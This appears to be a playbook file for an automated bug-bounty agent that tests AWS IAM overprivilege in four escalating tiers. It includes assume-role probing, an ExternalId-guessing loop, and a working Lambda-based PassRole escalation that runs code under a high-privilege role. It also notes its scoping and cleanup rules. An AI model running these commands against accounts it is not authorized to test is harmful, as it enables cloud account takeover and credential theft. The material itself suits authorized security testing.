---
type: aws_iam_overprivilege
max_iterations: 4
---

# AWS IAM Overprivilege Refinement Strategy

## Tier 1: Static audit (PMapper / CloudFox)

```
pmapper graph --account <id> create
pmapper query "preset privesc <principal_arn>"
cloudfox aws -p <profile> all-checks
```

**成功条件**: signal-a (permissive trust policies present) または privesc path 検出。
**次 tier トリガー**: 静的監査で発見されたが live で実証されていない。

## Tier 2: Active assume-role probe

```
aws sts assume-role --role-arn <target_role> \
  --role-session-name bb-hunter-test \
  --external-id "guess-or-blank"

# 取得した credentials で sts:GetCallerIdentity を呼んで確認
AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=... \
  aws sts get-caller-identity
```

**成功条件**: signal-b (assume + validated_action 成功)。
**次 tier トリガー**: external_id 必要 / MFA 必要 / SCP deny。

## Tier 3: ExternalId guessing + simulate-policy chained pivot

```
# external_id 推測 (CloudFormation StackId / partner name / customer-id)
for eid in "stack-1234" "<company>-tenant" "$(aws sts get-caller-identity --query Account --output text)"; do
  aws sts assume-role --role-arn <target> --role-session-name x --external-id "$eid"
done

# simulate-principal-policy で effective permissions を列挙
aws iam simulate-principal-policy \
  --policy-source-arn <target_role> \
  --action-names "s3:*" "dynamodb:*" "iam:*" "lambda:*" "secretsmanager:*"

# multi-hop assume (assumed credentials で次の assume-role)
```

**成功条件**: external_id ヒット OR 多段 assume で高特権到達。
**次 tier トリガー**: 全試行で deny。

## Tier 4: Indirect privesc primitive abuse

```
# iam:PassRole + lambda:CreateFunction (Tier 1 で path 検出済みの場合)
ZIP=$(mktemp).zip
echo 'def lambda_handler(e,c): import os; return os.popen("id").read()' > /tmp/h.py
zip "$ZIP" /tmp/h.py
aws lambda create-function --function-name bb-hunter-pe \
  --runtime python3.11 --role <high_priv_role_arn> \
  --handler h.lambda_handler --zip-file "fileb://$ZIP"
aws lambda invoke --function-name bb-hunter-pe /tmp/out.json
aws lambda delete-function --function-name bb-hunter-pe   # 後始末必須

# 別 primitive: ec2:RunInstances --iam-instance-profile, glue:CreateDevEndpoint,
# cloudformation:CreateStack with custom resource, etc.
```

**成功条件**: 任意コード実行で高特権 role の credentials を取得。
**尽きたら**: refuted_with_all_tiers (有効な privesc primitive なし)。

**重要**: Tier 4 は副作用が大きい (リソース作成 + 課金 + CloudTrail 監査ログ)。
engagement.json の `prohibited_actions` を確認、許可された場合のみ実行し、
作成リソースは **必ず削除** する。

## Tier Priority Rules

- **signal-i1 static_only_no_live** → Tier 2 (assume-role 試行)
- **signal-i2 assume_succeeds_no_action** → simulate-principal-policy で impactful action 探索
- **signal-i3 cross_account_pivot** → Tier 3 (multi-hop) を継続
- **CloudTrail enabled, RoE silent on disruption** → Tier 4 はスキップを推奨
